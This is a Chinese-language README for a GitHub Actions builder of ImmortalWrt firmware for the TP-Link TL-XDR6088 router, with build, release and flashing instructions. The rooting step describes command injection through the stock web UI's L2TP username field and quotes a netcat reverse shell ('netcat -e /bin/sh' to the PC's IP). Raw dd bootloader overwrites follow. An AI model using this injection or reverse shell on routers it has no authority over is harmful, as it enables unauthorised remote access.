# TP-Link TL-XDR6088 自编译固件（ImmortalWrt 25.12 + MTK 闭源驱动）

[![Build TP-Link TL-XDR6088 Firmware](https://github.com/Cyrusjy/tplink-6088-builder/actions/workflows/build-xdr6088.yml/badge.svg)](https://github.com/Cyrusjy/tplink-6088-builder/actions/workflows/build-xdr6088.yml)

用 GitHub Actions 云端编译 [chasey-dev/immortalwrt-mt798x-rebase](https://github.com/chasey-dev/immortalwrt-mt798x-rebase)（`25.12` 分支）源码，
产出 **TP-Link TL-XDR6088（MT7986A，512MB RAM / 128MB SPI-NAND）** 可刷固件。不用本机装 Linux、不吃本机资源。

> 本项目派生自 `Cyrusjy/ax6000-builder`：编译流水线、eBPF/BTF 注入、缓存与发布机制沿用那套已经跑通的方案；
> 设备 profile、`.config`、overlay、Release 说明与本文档全部换成 XDR6088。
> **设备支持来自上游源码的 `tplink_tl-xdr6088` 定义；本项目的 6088 实机刷机与无线驱动适配尚未经过验证**，
> 第一次刷机请按「刷机前必读」做好备份，并以每次构建出的 `build-info.txt` 为准确认实际产物。

## 这个仓库是什么

一个「编译器仓库」——只放配置和脚本，不放源码。编译时由 Actions 现拉上游源码
（浅克隆，约 1 分钟），所以：

- 不需要 fork 那个 7 万多 commit 的上游仓库，省磁盘、省时间
- 上游更新后直接重跑 workflow 即可，不用同步 fork
- 你的个人定制（插件、默认设置）都在本仓库里，干净可回溯

```
本仓库                        上游源码（编译时临时克隆）
├── .github/workflows/  ──┐
├── config/  .config      ├──► immortalwrt/  ──► make ──► 固件 + Release
├── scripts/ diy 脚本     │
└── files/  uci-defaults ─┘
```

| 路径 | 作用 |
| --- | --- |
| `.github/workflows/build-xdr6088.yml` | 云编译流水线（磁盘清理、缓存、profile 校验、BTF 校验、发 Release） |
| `config/xdr6088.config` | `.config`（单设备 `tplink_tl-xdr6088` + MTK 闭源 WiFi + HNAT + eBPF/BTF） |
| `scripts/diy-part1.sh` | feeds 更新后、应用 `.config` 前：包预检、feeds 镜像（可选） |
| `scripts/diy-part2.sh` | 应用 `.config` 后：向内核 config 注入 eBPF/BTF、WireGuard、sing-box 依赖符号并自检 |
| `scripts/find-kernel-config.sh` | 编译后定位内核 `.config`，校验 BTF 是否真正编入内核 |
| `files/etc/uci-defaults/99-xdr6088-custom` | 首次启动脚本：主机名 `XDR6088`、时区/中文、国内 NTP；不预置 WiFi 密码 |

## 固件包含什么

以下配置沿用自 `ax6000-builder`（两者同为 MT7986A + MT7976 4T4R 无线组合），
**具体版本号与包是否真正进固件，以每次 Release 的 `build-info.txt`（manifest 实测）为准**。

| 项目 | 内容 |
| --- | --- |
| 设备 / profile | **TP-Link TL-XDR6088**，OpenWrt profile `tplink_tl-xdr6088`，镜像格式 `sysupgrade.itb`（UBI） |
| 基线 | ImmortalWrt `25.12`（内核 6.12）+ MTK OpenWrt Feeds 补丁（`chasey-dev/immortalwrt-mt798x-rebase`） |
| 无线 | **MTK 原厂闭源驱动** `kmod-mt_wifi`（`mt_wifi` 7.6.7.3，固件 `mt7986-fw-20260601`，MT7976），SKU=`AX6000`，面板走 `luci-app-mtwifi-cfg` |
| 硬件加速 | `kmod-mediatek_hnat`（有线/无线 HNAT）、`kmod-warp`、`luci-app-turboacc-mtk`、`luci-app-eqos-mtk`（硬件 QoS） |
| eBPF | 内核：`BPF_SYSCALL / BPF_JIT / BPF_EVENTS / CGROUP_BPF / NET_CLS_BPF / NET_ACT_BPF / XDP_SOCKETS / DEBUG_INFO_BTF`；用户态：`kmod-sched-bpf`、`kmod-xdp-sockets-diag`、`bpftool-minimal`、`libbpf1` |
| DNS / 代理依赖 | `dnsmasq-full`；**不编入** `sing-box` / `momo` / `homeproxy` / `smartdns`，但预置了它们要用的内核依赖（`kmod-nft-queue`、`kmod-nfnetlink-queue`、`kmod-netlink-diag`、`ip-full`、`kmod-dummy` 等），刷机后可自行 `apk add` |
| VPN | WireGuard（`kmod-wireguard`、`wireguard-tools`、`luci-proto-wireguard`） |
| 常用插件 | `ttyd`、`ddns-go`、`msd_lite`（IPTV 组播转单播）、`vlmcsd`、`miniupnpd-nftables` + `luci-app-upnp`、`zram-swap`、`kmod-tcp-bbr`、`luci-theme-argon` |
| 调试工具 | `openssh-sftp-server`、`htop`、`tcpdump`、`nano`、`ethtool`、`tc-full`、`ebtables-legacy` |

关于 6088 与 AX6000 的差异：

- 两者的 SoC、RAM 容量（512MB）、双频 MT7976 组合一致，所以本配置沿用原 `ax6000-builder` 的
  MTK WiFi 构建选项（SKU=`AX6000`），**仅去掉了给红米灯效用的 `kmod-leds-ws2812b`**。
- 红米 AX6000 的 `mtkuboot` / `ubootmod` / `stock` 三种布局和 U-Boot 网页刷机方式**不适用于 6088**；
  本仓库固定只编 `tplink_tl-xdr6088`，不存在布局下拉选项。
- TP-Link 原厂固件不能直接上传这里的镜像升级，首次安装必须先替换 bootloader，详见下文刷机流程。
- **如果首次构建或刷机后发现无线异常，第一嫌疑点是 MTK 闭源 WiFi 的 SKU 选择**（6068/6088 的
  eFuse/EEPROM 校准数据与 SKU 表）；请保留串口日志与 `dmesg` 再反馈。

---

## 一、三步跑起来

### 1. 仓库

本仓库已建在 GitHub：<https://github.com/Cyrusjy/tplink-6088-builder>（Public）。

> ⚠️ 建议保持 **Public**：私有仓库的 Actions 每月只有 2000 分钟，本编译一次约
> 100–180 分钟，私有仓一个月只能编 10 次左右。公开仓库 Actions 时长不限。

### 2. 触发编译

仓库页 → **Actions** → 左侧 **Build TP-Link TL-XDR6088 Firmware** → **Run workflow**：

| 输入项 | 填什么 |
| --- | --- |
| `source_repo` | 默认 `chasey-dev/immortalwrt-mt798x-rebase`，不用改 |
| `source_ref` | 默认 `25.12`，不用改 |
| `profile` | 默认 `tplink_tl-xdr6088`（唯一选项，别改） |
| `make_jobs` | 留空 = 自动用 runner 核数 |

也可以直接推送到 `main` 的 `config/`、`scripts/`、`files/`、workflow 变更自动触发。
编译完成后自动在 **Releases** 里生成一个 release，tag 形如
`xdr6088-20261221-<上游短sha>-r<run_number>`，同时上传 Actions artifact（保留 30 天）和
`build-info.txt` / `kernel-config.txt` / `precheck.txt` 证据文件。

> 同一时间只跑一个 build（concurrency group `xdr6088-build`，新推送会取消旧的）；
> `dl/` 与 `ccache` 会按上游 commit 缓存并在成功后清理旧版本，第二次起会快一些。
> 首次构建若上游源码有变动（例如 profile 改名或包名失效），workflow 会直接报错并列出实际的 TP-Link 设备名，不会白编。

### 3. 产物一览

Release 里核心是这 4 个文件（前缀都是 `immortalwrt-mediatek-filogic-tplink_tl-xdr6088-`）：

| 产物 | 用途 |
| --- | --- |
| `...-preloader.bin` | BL2（preloader），**仅首次替换 bootloader 时**写入 `mtdblock9` 起始处 |
| `...-bl31-uboot.fip` | BL31 + U-Boot FIP，**仅首次替换 bootloader 时**写入 `mtdblock9` 偏移 `seek=28` |
| `...-initramfs-recovery.itb` | 内存救援/安装镜像，**TFTP 拉取启动**用（不写入 NAND，重启即失效重拉） |
| `...-squashfs-sysupgrade.itb` | 写入 NAND 的正式固件，在 initramfs 里或已运行 ImmortalWrt 的设备上用 `sysupgrade` 刷入 |

附带 `*.manifest`（固件包清单）、`sha256sums`、`profiles.json`，以及 workflow 追加的
`build-info.txt`、`kernel-config.txt`、`precheck.txt`。

> 这些名字与 U-Boot 内嵌的 `bootfile` 完全对应（前缀就是 `immortalwrt`，不是 `openwrt`），
> 做 TFTP 时请保持文件名原样，不要重命名。

---

## 二、刷机前必读（TL-XDR6088 专属）

1. **仅适用于 TP-Link TL-XDR6088**。XDR6086 / XDR4288 / XDR6080 虽然都在同一族
   `tplink_tl-xdr-common` 里，但镜像和 bootloader 不通用，**绝对不要混刷**；
   红米 AX6000 的固件、bootloader 与 6088 更没有任何兼容性。
2. **这里的 `.itb` 不是原厂 Web 升级包**。TP-Link 原厂固件校验签名，不能直接上传它；
   OpenWrt 官方与社区的做法是：原厂 root shell → 替换 bootloader → TFTP 启动 initramfs →
   `sysupgrade` 写入正式固件。**没有「直接上传新固件」的捷径**。
3. **替换 bootloader 是本流程风险最高的一步**。写入中途断电、写错设备或写错文件、
   用错机型的产物，都可能导致设备无法启动；恢复需要 **SPI-NAND 编程器 / 短接或串口救砖**，
   不是重刷一个固件就能解决的。上电前确认你在用的是 6088 的产物，并且 `preloader.bin` 与
   `bl31-uboot.fip` 来自**同一次构建**。
4. **先备份**。在拿到原厂 root shell 后、动 bootloader 之前，把 `/proc/mtd` 里的全部分区
   （至少 `factory_boot`、`factory_info`、`art`/校准分区、`bootloader` 等）备份到电脑并保留好。
   上游镜像会保留这些分区，但备份是你自己的最后一道保险。
5. 官方说明与权威依据：
   - OpenWrt Wiki（XDR-6088，含 Rooting / Installation / 已知问题，务必先看一遍）：
     <https://openwrt.org/toh/tp-link/xdr-6088>
   - OpenWrt 上游设备支持 commit（源码里的 defenv 与镜像命名）：
     <https://github.com/openwrt/openwrt/commit/21be2c26d555b33e9faf85be3e980876810b29d3>
   - 本项目发布页：<https://github.com/Cyrusjy/tplink-6088-builder/releases>

下面给出与本项目产物配套的完整操作顺序。**命令里的文件名请换成你下载到的 Release 实际版本。**

### 第 0 步：准备

- 一台有有线网卡的电脑（Windows 建议装好 Tftpd64 之类的 TFTP 服务端；Linux 用 `tftpd-hpa`）。
- 一根网线，**插在路由器的千兆 LAN 口**（4 个千兆口之一，不要插 2.5G 口或 WAN 口）。
- 从 Release 下载全部产物，并核对 `sha256sums`（至少核对下面要用到的 4 个文件）。
- 提前把 `immortalwrt-mediatek-filogic-tplink_tl-xdr6088-initramfs-recovery.itb` 放进 TFTP 根目录。
- 计划好备份的存放位置（U 盘或通过 `nc` 传回电脑）。

### 第 1 步：取得原厂固件的 root shell

原厂固件不开 SSH，需要按 OpenWrt Wiki 的 **Rooting** 章节，利用原厂 Web 管理的命令注入
（`stok` + 在 VPN 页面新建/禁用 L2TP 用户时触发的命令）拿到 root。大致环节：

1. 登录原厂 Web 管理页（默认 <http://192.168.1.1>，密码是你设置的管理密码），从当前 URL 里取到 `stok`。
2. 按 Wiki 给出的请求格式（`/stok=<stok>/ds`，JSON 的 `vpn.user.para`），在 L2TP 的 username 中注入命令。
   Wiki 示例的命令包括：创建临时目录、挂载 FAT32 U 盘、用自带 `opkg` 安装完整版 `netcat`，最后
   `netcat -e /bin/sh <电脑IP> <端口>` 反弹一个 root shell；电脑端用 `nc -nlvp <端口>` 监听。
3. 注意：每注入一条命令都需要新建一个 VPN 用户并在 **Web 界面禁用**时触发，执行完删除再建下一个；
   BusyBox 自带的 `nc` 功能受限，建议按 Wiki 用完整版 netcat。

> 不同原厂固件版本、地区的页面或校验不同，该漏洞利用不一定始终有效；如果第一步就无法完成，
> 请以 Wiki 的最新说明为准，不要盲目尝试其他「一键刷机工具」。本项目不提供原厂 Web 升级包。

### 第 2 步：在 root shell 里替换 bootloader（高风险）

先确认路由器上已有本 Release 的两个 bootloader 文件，且它们的 SHA-256 与 `sha256sums` 一致，
例如放在 `/tmp/`（文件名按实际版本替换）：

```sh
# 可在路由器上执行 sha256sum 核对，或与电脑端下载的文件比对
cd /tmp
sha256sum immortalwrt-mediatek-filogic-tplink_tl-xdr6088-preloader.bin \
          immortalwrt-mediatek-filogic-tplink_tl-xdr6088-bl31-uboot.fip
```

确认机型与分区后执行（**两条都要执行，顺序不能反**；中间不要断电、不要重启）：

```sh
dd bs=131072 conv=sync of=/dev/mtdblock9 if=/tmp/immortalwrt-mediatek-filogic-tplink_tl-xdr6088-preloader.bin
dd bs=131072 conv=sync of=/dev/mtdblock9 seek=28 if=/tmp/immortalwrt-mediatek-filogic-tplink_tl-xdr6088-bl31-uboot.fip
```

说明：

- `/dev/mtdblock9` 是 OpenWrt 上游文档对 XDR6088 原厂 `bootloader` 分区的写法；执行前可在原厂 shell 里
  用 `cat /proc/mtd` 核对分区布局（若你的固件版本分区表不同，请先停下来对照 Wiki，不要照搬）。
- 第一条写 preloader（BL2）到分区起始；第二条写 BL31+U-Boot（FIP）到 `seek=28`（即 28×128KiB = 3.5MiB 处）。
- 写完这两条后，**原厂系统已经无法启动**，设备将只认新的 OpenWrt 风格 U-Boot，所以接下来必须完成 TFTP 步骤。
- 不要用 Redmi AX6000 的 `fip-fixed-parts*.bin`、不要用 `mtd write` 命令、不要进什么 `192.168.31.1` 的 U-Boot 网页——那是红米的流程。

### 第 3 步：TFTP 启动 initramfs

该 U-Boot 的环境变量已固定：`ipaddr=192.168.1.1`、`serverip=192.168.1.254`，并从 TFTP
拉取 `immortalwrt-mediatek-filogic-tplink_tl-xdr6088-initramfs-recovery.itb`。

1. 电脑网卡设为静态 IP **`192.168.1.254`**，子网掩码 `255.255.255.0`（网关可填 `192.168.1.1`）。
   暂时关闭电脑上的 Wi-Fi / 其他网卡，以及防火墙对 UDP 69 的拦截。
2. 启动电脑上的 TFTP 服务端，根目录里放好（文件名必须一字不差）：
   `immortalwrt-mediatek-filogic-tplink_tl-xdr6088-initramfs-recovery.itb`。
3. 用网线连接电脑与路由器的**千兆 LAN 口**，给路由器**上电/重启**。
   U-Boot 找不到可启动的系统时会自动循环尝试 TFTP 下载（`boot_tftp_forever`），TFTP 服务端应能看到读请求。
   这个过程可能要等十几秒，耐心看 TFTP 日志。
4. 下载完成后路由器会从内存启动 OpenWrt。启动完成后：
   - 电脑改回自动获取 IP（DHCP），或者继续用静态 IP 也行；
   - 浏览器访问 <http://192.168.1.1>，或 `ssh root@192.168.1.1`（初始 root 密码为空）。
   - 此时运行的是 **initramfs（内存态）**，还没写入 NAND；**重启或断电会回到 TFTP 步骤重新拉取**，所以必须继续第 4 步。

如果 TFTP 一直没有请求：依次检查网线是否在千兆 LAN 口、电脑 IP 是否为 `192.168.1.254`、TFTP 绑定网卡与防火墙、
文件名是否与上面完全一致（区分大小写、不要改成 `openwrt-...`），然后重新上电。

### 第 4 步：sysupgrade 写入 NAND

在 initramfs 系统中刷入同一次构建的正式固件：

```sh
# 电脑端把 sysupgrade 镜像传到路由器（root 初始无密码，首次会提示确认指纹）
scp immortalwrt-mediatek-filogic-tplink_tl-xdr6088-squashfs-sysupgrade.itb root@192.168.1.1:/tmp/

# 登录路由器执行；从其他系统首次切换建议加 -n（不保留配置）
ssh root@192.168.1.1
sysupgrade -n /tmp/immortalwrt-mediatek-filogic-tplink_tl-xdr6088-squashfs-sysupgrade.itb
```

也可以在 LuCI「系统 → 备份/刷写固件」里上传同一个文件，不勾选保留配置。等待设备自动重启
（首次写入/格式化 UBI 约需几分钟，不要断电）。重启完成后电脑改回 DHCP，浏览器打开
<http://192.168.1.1>，`root` 密码为空（若你此前设置过则以你的为准）。**务必第一时间设置 root 密码**，
然后到 LuCI 的 MTK WiFi / `mtwifi-cfg` 页面手动配置 SSID 和密码（本固件不预置 WiFi）。

### 以后的升级

已经运行 ImmortalWrt 的 6088 不需要再动 bootloader/TFTP：

- Actions 跑一次新的构建，下载新 Release 的 `...-squashfs-sysupgrade.itb`（核对 sha256）；
- LuCI「系统 → 备份/刷写固件」上传并选择是否保留配置，或 SSH：
  `sysupgrade /tmp/immortalwrt-mediatek-filogic-tplink_tl-xdr6088-squashfs-sysupgrade.itb`；
- 本固件的 rootfs 是 squashfs，升级时不要使用 `-F` 强刷、不要刷非 6088 的镜像。

> 如果升级后无法启动：U-Boot 仍在，可以重新走第 3 步 TFTP 启动 `initramfs-recovery.itb` 后再刷入；
> 如果连 U-Boot 都损坏（例如 bootloader 写坏），就需要 SPI-NAND 编程器按备份恢复，这也是为什么第 2 步必须谨慎。

串口（3.3V TTL，115200 8N1）可查看 U-Boot/内核日志并进入 U-Boot 菜单，作为排障的备用通道；普通刷机不需要拆机。

---

## 三、自定义

### 加 / 减软件包

编辑 `config/xdr6088.config`，按 Kconfig 格式加 `CONFIG_PACKAGE_xxx=y`。如上面所说，上游对不存在的包会**静默丢弃**，
所以建议先在本机验证或直接用 Actions 验证，最终以 `build-info.txt` 的 manifest 实测为准。

### 改首次启动默认值

编辑 `files/etc/uci-defaults/99-xdr6088-custom`：hostname、时区/NTP、默认 LAN IP（已注释掉，按需取消注释）、
其它一次性 `uci set`。此脚本首次启动执行后会从系统中删除。WiFi 密码不要写在这里（由 MTK 闭源驱动的 `mtwifi-cfg` 管理）。

### 改内核 eBPF / 其它内核符号

`scripts/diy-part2.sh` 会把 `DEFCONFIG` 没暴露的符号追加到 `target/linux/mediatek/filogic/config-6.12`（eBPF/BTF、
nft-queue、WireGuard 等），并在 `make defconfig` 后回读自检。改这个脚本时要保留自检逻辑，否则「配了没生效」会静默发生。

### 本地编译（可选）

```sh
# 1) 克隆上游源码
git clone --depth=1 --branch 25.12 https://github.com/chasey-dev/immortalwrt-mt798x-rebase.git immortalwrt
cd immortalwrt

# 2) feeds
./scripts/feeds update -a
./scripts/feeds install -a

# 3) 先跑 part1（与源码同级，假设本仓库克隆在 ../tplink-6088-builder）
bash ../tplink-6088-builder/scripts/diy-part1.sh

# 4) 放配置、defconfig（注意在源码根目录）
cp ../tplink-6088-builder/config/xdr6088.config .config
make defconfig

# 5) part2（注入内核符号并自检）+ 覆盖层
bash ../tplink-6088-builder/scripts/diy-part2.sh
mkdir -p files && cp -a ../tplink-6088-builder/files/. files/

# 6) 编译（首次建议单线程 make -j1 V=s 排查依赖；成功后并行）
make -j$(nproc)
```

产物在 `bin/targets/mediatek/filogic/`。本机不在 Actions 上，workflow 里的 `prereq` 工具需要自己装齐（见 workflow 的 apt 列表）。

### 常见问题

| 现象 | 排查 |
| --- | --- |
| workflow 在「应用配置并 defconfig」失败：`profile tplink_tl-xdr6088 不存在或未启用` | 上游改了设备定义名或把它移出了 filogic。日志会列出当前源码实际提供的 `Device/tplink_*`，据此更新 `config/xdr6088.config` 和 workflow 的校验/注释 |
| Actions 编译成功，但产物里没有 `preloader.bin` / `bl31-uboot.fip` | 看 `build-info.txt` 的产物清单与 `precheck.txt`；先确认 profile 启用行存在、上游 `Device/tplink_tl-xdr6088` 仍带 `ARTIFACTS := preloader.bin bl31-uboot.fip` |
| 刷机后没有 WiFi | 本配置沿用 SKU=`AX6000`；收集 `dmesg`、`iwinfo`、`/etc/config/wireless` 及 manifest 中是否存在 `kmod-mt_wifi`，反馈到 Issue |
| `dd` 写 bootloader 后 TFTP 没反应 | 见第 3 步检查项；先用串口看 U-Boot 是否启动到 `boot_tftp_forever` |
| Actions 缓存配额告警 | 正常现象，成功后会自动清理旧 `dl-*`/`ccache-*` 条目；若持续告警看清理步骤日志里的 HTTP 状态（需要 `actions: write` 权限，workflow 已给） |

## 四、变更记录

- **2026-12-20 初始版本**：由 `ax6000-builder` 派生新建 `tplink-6088-builder`。
  - 设备改为 `tplink_tl-xdr6088`（上游 `filogic.mk` 原生定义）；删除红米专属的 `mtkuboot/ubootmod/stock` 选择、相关校验与 `kmod-leds-ws2812b`。
  - `config/xdr6088.config`：沿用原配置的 MTK 闭源 WiFi、HNAT/WARP、eBPF/BTF、sing-box 依赖等；移除仅红米需要的灯效驱动。
  - `files/etc/uci-defaults/99-xdr6088-custom`：主机名改为 `XDR6088`，保留时区/中文/NTP 默认值；不再包含红米的强制改密/布局设置。
  - workflow 改名为 `Build TP-Link TL-XDR6088 Firmware`，tag/artifact/Release 名与说明全面 6088 化；`profile` 仅允许 `tplink_tl-xdr6088`，校验失败时列出上游实际的 TP-Link 设备定义。
  - README 重写为 6088 的编译、刷机（原厂 root → 替换 bootloader → TFTP → sysupgrade）与风险说明。
  - 尚未在 6088 实机上验证；首次构建结果以 Release 的 `build-info.txt` 为准。
